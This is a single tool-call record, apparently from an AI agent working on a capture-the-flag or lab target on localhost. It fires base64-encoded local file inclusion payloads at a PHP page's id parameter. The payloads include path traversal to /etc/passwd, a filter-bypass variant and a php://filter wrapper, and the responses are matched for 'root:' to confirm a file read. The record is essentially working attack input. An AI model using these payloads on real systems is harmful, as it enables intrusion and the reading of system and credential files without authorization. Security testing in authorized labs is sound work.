# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"max-requests":8,"regexp-match":"(root:|attempt|not found|Kiddie)","url":"http://127.0.0.1:32826/post.php?id={{params(p)}}","variables":{"p":["U2NyaXB0S2lkZGllLXYy","{{base64(../../../../etc/passwd)}}","{{base64(/etc/passwd)}}","{{base64(../../../etc/passwd)}}","{{base64(....//....//....//etc/passwd)}}","{{base64(php://filter/convert.base64-encode/resource=/etc/passwd)}}","{{base64(EternalBlue)}}","{{base64(../../../etc/passwd)}}"]}},"identifier":"base64_lfi"}
```

